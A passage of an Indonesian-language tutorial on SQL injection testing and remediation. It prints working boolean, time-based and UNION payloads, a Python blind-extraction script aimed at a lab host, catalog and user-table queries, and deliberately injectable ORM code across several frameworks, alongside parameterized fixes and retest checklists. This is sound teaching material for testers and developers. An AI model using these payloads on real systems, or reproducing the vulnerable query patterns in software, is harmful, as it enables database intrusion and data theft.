```

Delapan pertanyaan per karakter, selalu — tidak pernah lebih, tidak pernah kurang. Biaya tetap itu punya dua keutamaan praktis: kedelapan pertanyaan itu independen, sehingga bisa diajukan secara paralel bila catatan ruang lingkup mengizinkannya; dan jika satu jawaban rusak oleh gangguan, hanya satu bit yang salah, dan mengajukan ulang satu pertanyaan itu memperbaikinya. Memilih di antara keduanya adalah penilaian, bukan ritual:

| Pendekatan | Pertanyaan per karakter | Di mana ia unggul |
|---|---|---|
| Pencarian biner | Sekitar tujuh, membagi dua rentang setiap kali | Lebih murah pada koneksi serial yang tenang |
| Per-bit | Tepat delapan, selalu | Lebih kokoh pada koneksi yang bising; satu jawaban rusak hanya merusak satu bit |


> [!TIP]
> Sering kali, langkah paling cerdik bukanlah memburu karakter sama sekali. Nama-nama nyata berasal dari kosakata kecil. Segelintir pertanyaan keanggotaan dapat menggantikan ekstraksi yang panjang:

```sql
1 AND (SELECT DATABASE()) IN ('labshop','shop','store','app','prod','production')
1 AND (SELECT DATABASE()) LIKE 'lab%'
```

Jika laporan hanya perlu *mengidentifikasi* basis data saat ini, satu jawaban keanggotaan yang benar membuktikannya. Selalu tanyakan apakah laporan membutuhkan nilainya, atau hanya klaim terverifikasi tentang nilai itu.

Pekerjaan buta runtuh tanpa disiplin, jadi sang operator menjaga kebiasaan-kebiasaan ini:

- **Verifikasi setiap karakter yang disimpulkan dengan cara kedua** sebelum mencatatnya. Inferensi buta tanpa verifikasi memproduksi temuan palsu.
- **Klasifikasikan respons berdasarkan lebih dari panjang** — status, kelompok panjang, dan satu penanda isi bersama-sama — karena perabot halaman seperti stempel waktu dan token membuat panjang mentah bergoyang.
- **Awasi kontrolnya.** Sesekali, ajukan ulang pertanyaan yang jawabannya sudah Anda ketahui. Jika yang diketahui-benar tiba-tiba terbaca salah, orakelnya tidak stabil — sesi kedaluwarsa, pembatasan laju, filter yang terbangun — dan jalannya pengujian berhenti alih-alih mencatat derau sebagai data.
- **Catat setiap pertanyaan dan jawaban.** Catatan itu sekaligus jalur audit yang dituntut catatan ruang lingkup dan satu-satunya cara memeriksa ulang inferensi tanpa menjalankan ulang ratusan permintaan.
- **Batasi laju Anda sendiri.** Ekstraksi buta haus permintaan. Volumenya disepakati di muka dan dijaga jauh di bawahnya.
- **Berhenti pada kedalaman pembuktian.** Awalan versi, nama basis data, satu kolom catatan uji: biasanya puluhan karakter. Pengujian yang menuju puluhan ribu permintaan telah meninggalkan wilayah pembuktian dan membutuhkan izin baru.

Skill ini membawa satu lingkaran inferensi lengkap yang dibatasi laju dalam Python, yang mewujudkan persis kebiasaan-kebiasaan itu — kontrol sebelum dan selama pengujian, batas panjang yang keras, jeda antarpermintaan, dan ekstraksi yang dibatasi pada satu nilai metadata:

```python
import requests, time, sys

BASE = "http://sqli-lab.local/product"
TRUE_MARKER = "Lab Widget"          # text present only when the row returns
session = requests.Session()

def ask(condition):
    # condition is a MySQL boolean expression over the injected id parameter
    r = session.get(BASE, params={"id": f"1 AND ({condition})"}, timeout=10)
    return TRUE_MARKER in r.text

def control_check():
    if not ask("1=1") or ask("1=2"):
        print("oracle unstable: control flipped, aborting", file=sys.stderr)
        sys.exit(1)

def extract(expr, max_len=32):
    # length by binary search
    lo, hi = 0, max_len
    while lo < hi:
        mid = (lo + hi + 1) // 2
        if ask(f"LENGTH(({expr})) >= {mid}"):
            lo = mid
        else:
            hi = mid - 1
    length = lo
    out = []
    for pos in range(1, length + 1):
        code = 0
        for bit in (1, 2, 4, 8, 16, 32, 64):
            if ask(f"(ASCII(SUBSTRING(({expr}),{pos},1)) & {bit}) = {bit}"):
                code |= bit
            time.sleep(0.2)          # rate discipline: stay well under scope ceiling
        out.append(chr(code))
        if pos % 5 == 0:
            control_check()
    return "".join(out)

control_check()
print(extract("SELECT DATABASE()"))
```

Baca skrip itu sebagai kebiasaan-kebiasaan tadi, yang dituliskan: ajukan satu pertanyaan, percaya penandanya, periksa kontrolnya, tidur sejenak, dan berhenti pada satu nilai.

## Langkah 6 — Ketika bahkan bayangan pun lenyap: penalaran berbasis waktu

> **Ide besar:** Buat basis data menunggu hanya bila syaratnya benar, dan jam menjadi orakelnya.

Kadang halaman tidak memberikan apa-apa sama sekali: status sama, isi sama, entah syarat Anda benar atau salah. Satu kanal tersisa — *waktu*.

Idenya adalah membuat basis data menunggu, tetapi hanya ketika syaratnya benar. Jika jawaban "benar" tiba terasa lebih lambat daripada jawaban "salah", jam menjadi orakelnya. Pada MySQL, penantian bersyarat tampak seperti ini:

```sql
1 AND IF(ASCII(SUBSTRING((SELECT DATABASE()),1,1)) > 100, SLEEP(2), 0)
```

Dalam kata-kata: "jika kode karakter pertama di atas 100, tidur selama dua detik; jika tidak, jangan lakukan apa-apa." Mesin-mesin lain dalam skill berbicara dalam dialek mereka sendiri untuk kalimat yang sama. PostgreSQL:

```sql
1 AND 1=(SELECT CASE WHEN (SELECT current_user='pgapp')
                      THEN (SELECT 1 FROM pg_sleep(2)) ELSE 0 END)
```

SQL Server, di mana penantian adalah pernyataan terpisah dan karenanya memerlukan driver yang mengizinkan pernyataan <mark>bertumpuk</mark> (stacked) — lebih dari satu pernyataan dalam satu pengiriman, sifat yang ditentukan driver sama besarnya dengan mesin:

```sql
1; IF (SELECT DB_NAME())='ReportDB' WAITFOR DELAY '0:0:2'--
```

Klaim waktu adalah klaim *pengukuran*, dan ia berdiri atau jatuh pada kalibrasi. Protokol yang diresepkan skill:

1. Kumpulkan setidaknya dua puluh sampel garis dasar dari permintaan yang tidak dimodifikasi, pada waktu yang sama dalam sehari dan melalui jalur jaringan yang sama. Catat setiap latensi; jangan ratakan distribusinya hingga hilang.
2. Hitung median dan persentil ke-95 — nilai yang tidak dilampaui 95% sampel. Pada hosting bersama, persentil ke-95 umumnya berada di dua sampai tiga kali median.
3. Pilih penundaan yang berdiri jelas di atas jitter: setidaknya tiga kali rentang di atas median. Jika median 120 ms dan persentil ke-95 adalah 300 ms, penundaan dua detik tidak ambigu dan penundaan 500 ms ambigu.
4. Kirim muatan penundaan dengan syarat *salah* dan pastikan tidak ada penundaan — membuktikan penantian itu bersyarat, bukan efek samping ukuran atau bentuk muatan.
5. Putar permintaan benar, salah, dan garis dasar, minimal lima putaran, dan laporkan median per kelas — jangan pernah satu sampel terbaik.
6. Jika sampel salah atau garis dasar mana pun melampaui separuh nilai penundaan, kanal itu terlalu bising pada penundaan tersebut: naikkan penundaan satu kali, atau tinggalkan kanal waktu dan katakan demikian.

> [!WARNING]
> Perangkap yang memproduksi temuan palsu di sini patut disebutkan namanya, karena setiap perangkap telah menipu seseorang: koneksi dingin atau jabat tangan TLS baru (penyiapan koneksi terenkripsi dari fondasi) yang membuat permintaan pertama lambat; klien yang diam-diam mencoba ulang permintaan lambat dan menggandakan waktu teramati; cabang benar yang tersimpan di tembolok sehingga sampel benar berikutnya menjadi cepat; dan pekerjaan batch tenant lain pada mesin yang sama, yang tidak bisa dibedakan dari penundaan Anda dalam satu sampel. Rotasi dan pengulangan adalah satu-satunya pertahanan — itulah sebabnya protokol menuntut putaran, bukan sampel.

Satu peringatan khusus mesin dari skill: `SLEEP` MySQL di dalam kueri yang mengembalikan banyak baris akan tidur *per baris*, sehingga penundaan "dua detik" bisa berlipat. Kunci jumlah baris dengan konteks di sekitarnya — pencarian ID tunggal seperti milik kita — atau pengukurannya tidak berarti.

> [!IMPORTANT]
> Dan aturan tetapnya, sekali lagi: pembuktian berbasis waktu adalah kanal buta yang paling mengganggu. Utamakan orakel boolean atau kesalahan kapan pun mereka ada, gunakan penundaan terkecil yang melampaui jitter — biasanya dua sampai lima detik untuk pembuktian, jangan pernah puluhan secara bawaan — dan berhenti segera jika penundaan mulai mengantre bagi pengguna lain.

## Langkah 7 — Meminta seluruh baris sekaligus: apa yang sebenarnya dilakukan UNION

> **Ide besar:** UNION menumpuk baris pertanyaan kedua di bawah pertanyaan pertama — dan halaman menampilkannya seolah baris itu memang miliknya.

Sejauh ini sang operator membujuk keluar nilai-nilai tunggal melalui kesalahan dan bayangan. Ada kanal yang lebih langsung, dan memahaminya secara konseptual melengkapi gambaran tentang apa *itu* injeksi.

`UNION` adalah kata SQL untuk "tumpuk hasil pertanyaan kedua di bawah hasil pertanyaan pertama." Jika halaman mengambil baris-baris yang dikembalikan pertanyaannya dan menampilkannya — mencetaknya ke dalam respons — maka baris pertanyaan kedua yang ditumpuk ikut ditampilkan juga, di tempat yang sama, seolah-olah mereka memang milik sana.

Itulah keseluruhan triknya. Sisanya adalah mencocokkan bentuk.

Sebuah UNION hanya bekerja jika kedua pertanyaan mengembalikan jumlah kolom yang sama dengan jenis nilai yang kompatibel. Jadi sang operator pertama-tama menemukan jumlah kolom, dengan menumpuk pertanyaan yang terbuat dari penampung kosong — `NULL`, kata SQL untuk "tidak ada nilai, tidak bertipe tertentu" — dan menambahkan satu penampung dalam satu waktu hingga kesalahan lenyap:

```sql
-1 UNION SELECT NULL#
-1 UNION SELECT NULL,NULL#
-1 UNION SELECT NULL,NULL,NULL#
-1 UNION SELECT NULL,NULL,NULL,NULL#
```

`-1` adalah nomor produk yang tidak ada, sehingga pertanyaan asli tidak mengembalikan apa-apa dan hanya baris tumpukan yang bisa tampil. `#` adalah penanda komentar MySQL, yang merapikan apa pun yang dimiliki kalimat asli setelah titik injeksi. Pada halaman kita, permintaan ketiga berhasil: kueri produk memiliki tiga kolom.

Berikutnya, sang operator mempelajari kolom mana dari kolom-kolom itu yang benar-benar dicetak di halaman, dan dalam jenis kolom apa, dengan menempatkan penanda unik pada satu posisi dalam satu waktu:

```sql
-1 UNION SELECT 111, 'muse-marker-7f3a', 333#
```

Posisi mana pun yang menampilkan `muse-marker-7f3a` dalam respons adalah posisi yang menampilkan string. Lalu nilai pembuktian masuk ke kursi itu:

```sql
-1 UNION SELECT 111, CONCAT(0x7e, VERSION(), 0x7e, DATABASE(), 0x7e, USER(), 0x7e), 333#
```

Satu respons kini membawa versi, basis data saat ini, dan akun yang dipakai aplikasi untuk terhubung — `USER()`, misalnya `labapp@sqli-lab.local`. Seluk-beluk yang patut dicatat: `CURRENT_USER()` mengembalikan akun yang dipakai untuk pemeriksaan hak istimewa, yang bisa berbeda dari `USER()` ketika kode tersimpan berjalan dengan hak pemiliknya. Perbedaan itu sendiri adalah konteks yang dapat dilaporkan, karena hak istimewa menentukan seberapa besar arti semua ini.

Ketika halaman hanya menampilkan baris pertama, banyak nilai dapat dilipat menjadi satu kolom dengan `GROUP_CONCAT`, yang menggabungkan baris-baris menjadi satu string:

```sql
-1 UNION SELECT 111, GROUP_CONCAT(table_name SEPARATOR 0x2c), 333 FROM information_schema.tables WHERE table_schema = DATABASE()#
```

<mark>`information_schema`</mark> layak dijelaskan dengan sederhana: ia adalah katalog basis data tentang dirinya sendiri — tabel yang mencatat tabel, kolom yang mencatat kolom — yang dapat dibaca, pada setiap mesin dalam bab ini, untuk apa pun yang diizinkan dilihat oleh akun yang terhubung. Ia adalah cara operator memetakan basis data tanpa menyentuh isinya.

Peringatan jujur untuk kanal ini:

- MySQL bertipe longgar dalam UNION: penanda string dalam kolom angka biasanya tetap tampil, karena MySQL mengonversi tipe alih-alih menolak. Penanda yang tampil karenanya membuktikan kanal, bukan tipe kolom aslinya. PostgreSQL dan Oracle ketat — kesalahan ketidaksesuaian tipe di sana adalah *kemajuan*, karena ia memberi tahu Anda bahwa posisi itu bertipe angka.
- Jika hasil diberi halaman atau diurutkan setelah pengambilan, baris tumpukan bisa mendarat di halaman berikutnya. Periksa jumlah dan semua halaman sebelum menyimpulkan kegagalan.
- `GROUP_CONCAT` memiliki batas panjang bawaan 1024 byte; daftar yang terpotong adalah batas tampilan, bukan keseluruhan skema — dan untuk pembuktian, beberapa nama tabel pertama sudah cukup.

Bacaan metadata minimum untuk pembuktian — dan tidak ada yang melampauinya tanpa izin terpisah — adalah bentuk-bentuk ini:

```sql
SELECT schema_name FROM information_schema.schemata;
SELECT table_name FROM information_schema.tables WHERE table_schema = DATABASE();
SELECT column_name, column_type FROM information_schema.columns WHERE table_name = 'products';
SELECT user, host FROM mysql.user;
SELECT grantee, privilege_type FROM information_schema.user_privileges WHERE grantee = "'labapp'@'sqli-lab.local'";
```

Hasil kosong dari katalog biasanya berarti akun itu tidak punya hak atas skema tersebut — bukan bahwa skemanya kosong. Dan kesalahan izin pada daftar pengguna itu sendiri adalah bukti tentang konteks hak istimewa: apa yang *tidak bisa* dilakukan akun aplikasi membatasi apa yang bisa dicapai bug ini, dan laporan yang jujur menyatakannya demikian.

> [!NOTE]
> Sepatah kata tentang kanal yang tersisa, out-of-band, demi kelengkapan: ia membuat basis data memulai interaksi jaringan — biasanya pencarian DNS, pencarian buku alamat internet — ke infrastruktur yang dikendalikan penguji, mengodekan paling banyak penanda sintetis pendek. Ia dipakai hanya ketika setiap kanal in-band dan buta gagal, hanya dengan infrastruktur pendengar yang disetujui dalam catatan ruang lingkup, dan panggilan balik yang hilang dicatat sebagai *tidak teramati*, jangan pernah sebagai *aman*: penyaringan, tembolok, dan fitur yang dinonaktifkan semuanya menekan panggilan balik pada sistem yang sangat rentan sekalipun.

## Langkah 8 — Menemukan bug yang sama dengan membaca: tinjauan kode

> **Ide besar:** Untuk setiap temuan pintu keluar darurat, ajukan satu pertanyaan: apakah data permintaan mencapai string itu?

Semua yang sejauh ini menyerang halaman dari luar. Bug yang sama dapat ditemukan dari dalam, dengan membaca kode — dan tinjauan kode menjelaskan *mengapa* halaman berperilaku sebagaimana adanya, yang tidak bisa dilakukan pengujian kotak hitam sendirian.

Aplikasi modern jarang menulis SQL mentah dengan tangan untuk pekerjaan biasa. Mereka memakai <mark>ORM</mark> — object-relational mapper, pustaka yang mengubah "temukan produk dengan nama ini" dalam bahasa pemrograman menjadi SQL untuk Anda, dan — untuk pengikatan nilai biasa — mengikat nilai-nilai itu dengan aman. Itulah sebabnya injeksi klasik bertahan bukan di jalur normal ORM melainkan di <mark>pintu keluar daruratnya</mark> (escape hatch): fitur yang memungkinkan pengembang menyerahkan sepotong SQL mentah kepada pustaka. Tinjauan berarti melakukan grep — mencari di basis kode — untuk pintu-pintu keluar itu dan menelusuri apakah data permintaan mencapainya.

Skill bekerja kerangka demi kerangka. Pola yang harus dikenali selalu berbentuk sama dengan pakaian berbeda.

Pada Hibernate milik Java, bawaan amannya mengikat parameter bernama:

```java
Query<Product> q = session.createQuery(
    "from Product p where p.name = :name", Product.class);
q.setParameter("name", userInput);
```

Bentuk yang rentan menempelkan teks sebagai gantinya:

```java
// String concatenation into HQL — injectable in the name value
String hql = "from Product p where p.name = '" + userInput + "'";
session.createQuery(hql, Product.class).list();

// createNativeQuery with formatting — full SQL injection, not just HQL
session.createNativeQuery(
    String.format("SELECT * FROM products WHERE id = %s", id)).list();

// ORDER BY fragment supplied by the caller
session.createQuery("from Product p order by " + sortKey, Product.class).list();
```

Pada Django milik Python, pencarian biasa terparameterisasi —

```python
Product.objects.filter(name=user_input)
```

— sedangkan pintu keluar darurat yang terdokumentasi adalah tempat masalah tinggal:

```python
# extra(where=...) with string formatting — the classic Django escape hatch
Product.objects.extra(where=[f"name = '{user_input}'"])

# extra() with params is safe; extra() with % formatting is not
Product.objects.extra(where=["name = %s"], params=[user_input])   # safe form

# RawSQL annotation expression built from input
from django.db.models.expressions import RawSQL
Product.objects.annotate(score=RawSQL(f"score + {boost}", ()))

# Model.objects.raw with formatting
Product.objects.raw(f"SELECT * FROM products WHERE id = {product_id}")

# cursor execution with formatting, bypassing the ORM entirely
from django.db import connection
with connection.cursor() as cur:
    cur.execute(f"SELECT * FROM products WHERE name = '{user_input}'")
```

Pada Ruby on Rails, syarat hash dan variabel ikat adalah bentuk aman —

```ruby
Product.where(name: user_input)
Product.where("name = ?", user_input)
Product.where("name = :name", name: user_input)
```

— dan interpolasi adalah petunjuknya:

```ruby
Product.where("name = '#{user_input}'")                 # interpolation
Product.where("name = " + user_input)
Product.order(user_input)                               # raw ORDER BY string
Product.order("#{params[:sort]} #{params[:direction]}") # the textbook Rails sort bug
Product.select(user_input)                              # identifier/list injection
Product.where(id: params[:ids].join(","))               # usually coerced; check the type path
Product.find_by_sql(["SELECT * FROM products WHERE name = '%s'", user_input]) # %s in find_by_sql is NOT a bind in older usage patterns — verify per Rails version
```

Pada Sequelize dan Knex milik Node, replacements dan bindings aman:

```js
// Sequelize replacements — safe
await sequelize.query("SELECT * FROM products WHERE name = :name",
  { replacements: { name: userInput }, type: QueryTypes.SELECT });

// Sequelize where with attributes — safe
await Product.findAll({ where: { name: userInput } });

// Knex bindings — safe
await knex("products").where("name", userInput);
await knex.raw("SELECT * FROM products WHERE name = ?", [userInput]);
```

dan penempelan template literal tidak aman:

```js
await sequelize.query(`SELECT * FROM products WHERE name = '${userInput}'`);
await Product.findAll({ order: [[userInput, "ASC"]] });        // column position, check version behaviour
await Product.findAll({ where: sequelize.literal(`stock > ${minStock}`) });
await knex.raw(`SELECT * FROM products WHERE name = '${userInput}'`);
await knex("products").orderByRaw(userInput);
await knex("products").whereRaw(`name = '${userInput}'`);
```

Dan pada Prisma, nama API-nya sendiri yang menarik garisnya — template bertanda mengikat nilai, varian `Unsafe` tidak bisa:

```ts
// Safe: tagged template parameterizes values automatically
const rows = await prisma.$queryRaw`
  SELECT * FROM products WHERE name = ${userInput}`;

// Safe: $queryRaw with Prisma.sql fragments composed carefully
import { Prisma } from "@prisma/client";
const where = Prisma.sql`WHERE name = ${userInput}`;
```

```ts
// String built first, then passed — Prisma cannot parameterize a finished string
const sql = "SELECT * FROM products WHERE name = '" + userInput + "'";
await prisma.$queryRawUnsafe(sql);

// $executeRawUnsafe with formatting — same issue on the write path
await prisma.$executeRawUnsafe(
  `UPDATE products SET price = ${price} WHERE id = ${id}`);

// Prisma.raw on a fragment containing user input
await prisma.$queryRaw`SELECT * FROM products ORDER BY ${Prisma.raw(sortKey)}`;
```

Daftar periksa tinjauan yang disuling skill dari semua ini muat di kartu indeks: untuk setiap temuan pintu keluar, ajukan satu pertanyaan — *apakah data permintaan mencapai string itu?*

| Framework | Search terms | Question per hit |
|---|---|---|
| Hibernate/JPA | `createQuery(`, `createNativeQuery`, `String.format`, `+` inside query strings | Does request data reach the string? |
| Django | `extra(`, `RawSQL`, `.raw(`, `cursor.execute` with f-string or `%` | Are params passed as parameters or formatted in? |
| Rails | `where("`, `order(params`, `find_by_sql`, `select(params`, string interpolation in query methods | String form or hash/bind form? |
| Sequelize | `literal(`, `sequelize.query` with template literals, `order:` from request | Are replacements used for every value? |
| Knex | `raw(`, `whereRaw`, `orderByRaw` with template literals | `?`/`??` bindings or interpolation? |
| Prisma | `$queryRawUnsafe`, `$executeRawUnsafe`, `Prisma.raw` | Does request data enter the string? |

Tiga pelajaran tinjauan layak ditekankan, karena masing-masing telah menyembunyikan bug nyata di balik permukaan yang tampak aman:

- **Panggilan terparameterisasi tetap bisa mengikat variabel yang salah** — misalnya mengikat salinan masukan yang sudah dibersihkan sementara yang asli ditempelkan. Telusuri variabel persisnya, bukan niatnya.
- **Prosedur tersimpan bisa aman di luar dan dinamis di dalam.** Situs pemanggil mengikat parameternya dengan indah, lalu badan prosedur menempelkan parameter itu ke kalimat baru dan menjalankannya. Lapisan web tampak bersih; bug tinggal satu lapisan di bawahnya. Baca badan prosedur, atau nyatakan dengan gamblang dalam laporan bahwa mereka tidak tersedia.
- **Nilai tersimpan meledak belakangan.** Nilai yang disimpan dengan aman hari ini bisa ditempelkan ke kueri berbeda esok hari — di panel admin, ekspor, pekerjaan batch — sering kali di bawah akun yang lebih berhak istimewa. Inilah injeksi <mark>orde kedua</mark>, dan itulah sebabnya "permintaan penyimpanan teruji bersih" bukanlah akhir audit. Basis data bukanlah mesin cuci: string tersimpan tetaplah data yang dikendalikan penyerang.

## Langkah 9 — Perbaikan yang benar: pisahkan kalimat dari nilai

> **Ide besar:** Kirim bentuk kalimatnya terlebih dahulu dan nilai-nilainya secara terpisah, sehingga tata bahasa ditetapkan sebelum teks pengunjung mana pun tiba.

Sekarang perbaikannya, dan ada baiknya memahami *mengapa* ia bekerja, karena alasan itulah yang membedakan perbaikan dari filter.

```diff
- Bukan filter dan bukan daftar blokir di depan kalimat yang ditempel
+ Memisahkan kalimat dari nilai, sehingga tata bahasa ditetapkan sebelum teks pengunjung mana pun tiba
```

Pola yang rentan menempelkan kalimat dan nilai menjadi satu teks *sebelum* basis data melihatnya, sehingga basis data tidak bisa membedakan tata bahasa dari data. Perbaikan yang benar — <mark>kueri terparameterisasi</mark>, juga disebut <mark>pernyataan yang disiapkan</mark> (prepared statement) — membalik urutan kejadiannya:

1. Program mengirimkan kepada basis data *bentuk* kalimat terlebih dahulu, dengan penampung — tanda `?` atau penanda bernama — di tempat setiap nilai akan masuk.
2. Basis data mengurai bentuk itu dan menetapkan tata bahasanya. Rencananya sudah pasti; tata bahasa tidak bisa berubah lagi.
3. Program kemudian mengirim nilai-nilai secara terpisah, dan basis data menyisipkannya *sebagai data saja*, ke dalam bentuk yang sudah tetap.

Tanda kutip di dalam nilai kini tidak punya arti tata bahasa sama sekali. Ia hanyalah karakter dalam string yang dipegang basis data, sebagaimana tanda kutip di dalam sel lembar kerja hanyalah karakter. Teks pengunjung tidak bisa lagi ikut menulis kalimat, karena kalimat itu sudah selesai sebelum teksnya tiba.

Inilah perbaikannya pada tumpukan yang baru saja Anda lihat rusak. Pertama, Hibernate, mengikat nilai ke penampung bernama alih-alih menempelkannya:

```java
Query<Product> q = session.createQuery(
    "from Product p where p.name = :name", Product.class);
q.setParameter("name", userInput);
```

Django, meneruskan nilai sebagai parameter di samping klausul alih-alih memformatnya masuk — dan, lebih baik lagi, memakai pencarian biasa ORM, yang mengikat untuk Anda:

```python
# extra() with params is safe; extra() with % formatting is not
Product.objects.extra(where=["name = %s"], params=[user_input])   # safe form
```

```python
Product.objects.filter(name=user_input)
```

Rails, dalam bentuk ikat:

```ruby
Product.where("name = ?", user_input)
Product.where("name = :name", name: user_input)
```

Sequelize dan Knex, dengan replacements dan bindings:

```js
// Sequelize replacements — safe
await sequelize.query("SELECT * FROM products WHERE name = :name",
  { replacements: { name: userInput }, type: QueryTypes.SELECT });

// Knex bindings — safe
await knex("products").where("name", userInput);
await knex.raw("SELECT * FROM products WHERE name = ?", [userInput]);
```

Dan Prisma, memakai template bertanda yang memparameterisasi secara otomatis:

```ts
// Safe: tagged template parameterizes values automatically
const rows = await prisma.$queryRaw`
  SELECT * FROM products WHERE name = ${userInput}`;
```

Tiga hal yang *tidak* dilakukan parameterisasi — dan perbaikan yang benar menangani masing-masing secara terpisah:

**Pengidentifikasi tidak bisa diikat.** Penampung bisa menggantikan nilai, tidak pernah nama tabel, nama kolom, kolom urutan, atau arah urutan: tata bahasa membutuhkan mereka tetap sebelum nilai tiba, pada setiap mesin. Perbaikan untuk slot-slot itu adalah <mark>daftar izinkan</mark> (allow-list) — program memetakan pilihan pengunjung melalui daftar tetap di sisi server ("jika mereka meminta `name`, pakai kolom ini; jika `price`, kolom itu; selain itu, tolak") sehingga satu-satunya pengidentifikasi yang bisa mencapai kalimat adalah yang ditulis pemrogram.

**Pola perlu wildcard-nya diloloskan.** Di dalam pola pencarian `LIKE`, `%` dan `_` adalah karakter khusus yang memperluas pencarian. Itu bukan injeksi tata bahasa, tetapi ia adalah kebocoran informasi ketika pencarian melintasi batas izin. Perbaikannya mengikat nilai *dan* meloloskan wildcard-nya, dengan menyebutkan karakter lolos secara eksplisit:

```sql
WHERE name LIKE ? ESCAPE '\'
```

**Prosedur tersimpan harus mengikat di dalam juga.** Mekanisme parameterisasi mesin itu sendiri, dipakai dengan benar, tampak seperti ini pada SQL Server — pernyataan dinamis menerima nilainya sebagai parameter yang dinyatakan alih-alih sebagai teks tempelan:

```sql
EXEC sp_executesql
  N'SELECT * FROM orders WHERE customer = @c',
  N'@c nvarchar(100)',
  @c = @customer;
```

Di sekitar perbaikan inti itu, catatan pertahanan menambahkan kebiasaan pendukung: validasi tipe di perbatasan (urai bilangan bulat sebagai bilangan bulat dan tanggal sebagai tanggal sebelum kueri apa pun berjalan); beri akun basis data aplikasi hanya hak yang dibutuhkan fungsinya, tanpa akses berkas host dan tanpa hak administratif; kembalikan kesalahan generik kepada klien sambil mencatat kesalahan basis data terperinci di sisi server; nonaktifkan kueri bertumpuk di tingkat driver ketika aplikasi tidak membutuhkannya; audit pintu keluar ORM dalam tinjauan dengan kecurigaan yang sama seperti SQL tulisan tangan; dan perlakukan firewall aplikasi web apa pun — filter yang duduk di depan situs, memblokir permintaan yang tampak mencurigakan — hanya sebagai pertahanan berlapis. Filter membeli waktu. Ia bukan perbaikan, dan langkah berikutnya menunjukkan cara membedakannya.

## Langkah 10 — Uji ulang: membuktikan perbaikan, bukan sekadar memercayainya

> **Ide besar:** Perbaikan adalah klaim, dan klaim diuji — putar ulang pembuktian awal sampai ia tidak menghasilkan apa-apa sama sekali.

Perbaikan adalah klaim, dan klaim diuji.

Sang operator memutar ulang pembuktian asli — tanda kutip, pasangan benar/salah, komentar versi — dan variannya, terhadap halaman yang diperbaiki. Sesudah perbaikan parameterisasi yang sesungguhnya, tidak satu pun menghasilkan perbedaan apa pun: benar dan salah berperilaku identik, karena syarat itu tidak pernah dievaluasi; ia hanyalah teks yang dicari.

Lalu uji ulang meluas, karena perbaikan terkenal diterapkan pada tepat satu parameter:

- Uji ulang slot kolom urutan, arah urutan, dan ukuran halaman secara terpisah — slot yang tidak mungkin dicakup parameterisasi, yang kini seharusnya masuk daftar izinkan.
- Uji ulang parameter saudara dan endpoint saudara yang berbagi pembangun kueri yang sama.
- Uji ulang melalui tipe konten lain yang diterima API — formulir, JSON, multipart — karena pengurainya berbeda.
- Periksa badan prosedur di balik endpoint, atau catat bahwa mereka tidak tersedia untuk ditinjau.
- Pada tumpukan PHP/MySQL, pastikan charset koneksi dan pengaturan emulasi prepare, sudut historis di mana pernyataan "prepared" diam-diam ditempelkan di sisi klien.
- Pastikan perilaku kesalahan sesudah perbaikan bersifat generik bagi klien dan terperinci hanya di log server.

Daftar periksa verifikasi skill untuk klaim perbaikan adalah persis keenam item itu. Uji ulang yang hanya memutar ulang satu muatan yang dilaporkan, pada satu parameter yang dilaporkan, adalah cara paling umum bug "yang sudah diperbaiki" bertahan hidup — bergeser satu parameter.

Terakhir, temuan itu sendiri ditulis dalam bentuk Bukti → Temuan → Jalur yang dipakai skill di mana-mana: permintaan dan respons mentah sebagai bukti; hasil yang ditafsirkan — endpoint, parameter, kanal, mesin, akar penyebab, dampak yang terbukti terlebih dahulu dan dampak yang masuk akal diberi label jelas — sebagai temuan; dan jalur serangan, radius ledakan, jalur perbaikan, serta catatan uji ulang sebagai jalur. Teks kesalahan dikutip kata per kata, nilai yang terpotong dilaporkan sebagai awalan dan disebut awalan, dan fakta yang disimpulkan diberi label disimpulkan. Laporan yang memisahkan apa yang terbukti dari apa yang masuk akal lebih bisa dipercaya, dan lebih bisa ditindaklanjuti, daripada laporan yang menggabungkan keduanya.

## Kisah ini, diceritakan ulang dalam satu napas

> **Ide besar:** Berpikirlah seperti basis data, ukurlah seperti ilmuwan, berhentilah seperti profesional.

Sebuah halaman menempelkan teks pengunjung ke dalam kalimat basis data. Seorang penguji dengan izin tertulis mencatat garis dasar, merusak kalimat dengan satu tanda kutip, membuktikan kendali tata bahasa dengan pasangan benar/salah yang tidak bisa dihasilkan penjelasan tak berdosa, lalu — melalui kesalahan ketika basis data mengeluh dengan suara keras, melalui perilaku ketika ia diam, dan melalui jam ketika ia tidak memberi apa-apa lagi — mengajukan pertanyaan terkecil yang membuktikan kanal: sebuah versi, nama basis data, sebuah akun. Pola penempelan yang sama muncul dalam tinjauan kode, bersembunyi di pintu keluar ORM dan badan prosedur. Dan perbaikannya bukanlah filter dan bukan daftar blokir: ia adalah memisahkan kalimat dari nilai, sehingga tata bahasa ditetapkan sebelum teks pengunjung mana pun tiba — dengan daftar izinkan untuk slot yang tidak akan pernah bisa diikat, hak paling sedikit untuk akun yang bertanya, dan uji ulang yang memutar pembuktian itu hingga tidak menghasilkan apa-apa sama sekali.

Itulah keseluruhan kerajinan bab ini: berpikirlah seperti basis data, ukurlah seperti ilmuwan, berhentilah seperti profesional.

## Sumber & bacaan lanjutan

- OWASP — SQL Injection Prevention Cheat Sheet. Parameterization, allow-listing for identifiers, and the defence model used in this chapter. https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html
- OWASP — Testing for SQL Injection (WSTG-INPV-05), OWASP Web Security Testing Guide. Detection and confirmation methodology. https://owasp.org/www-project-web-security-testing-guide/
- CWE-89 — Improper Neutralization of Special Elements used in an SQL Command ('SQL Injection'). MITRE. The weakness definition this chapter's findings map to. https://cwe.mitre.org/data/definitions/89.html
- PortSwigger Web Security Academy — SQL injection. Lab-backed treatment of UNION, blind, error-based, and out-of-band techniques. https://portswigger.net/web-security/sql-injection
- PortSwigger Web Security Academy — SQL injection cheat sheet. Per-engine function and comment syntax tables. https://portswigger.net/web-security/sql-injection/cheat-sheet
- sqlmap project — official documentation and wiki. Flag semantics for `--technique`, `--level`, `--risk`, `--tamper`, and `--second-url`. https://sqlmap.org/ and https://github.com/sqlmapproject/sqlmap/wiki/Usage
- MySQL 8.0 Reference Manual — XML functions (`EXTRACTVALUE`, `UPDATEXML`), `LOAD_FILE`, `INTO OUTFILE`, `secure_file_priv`, and information_schema. Oracle. https://dev.mysql.com/doc/refman/8.0/en/
- PostgreSQL Documentation (15/16) — `COPY`, `pg_sleep`, casts and type resolution, `pg_roles`, and the server-file/program roles. https://www.postgresql.org/docs/current/
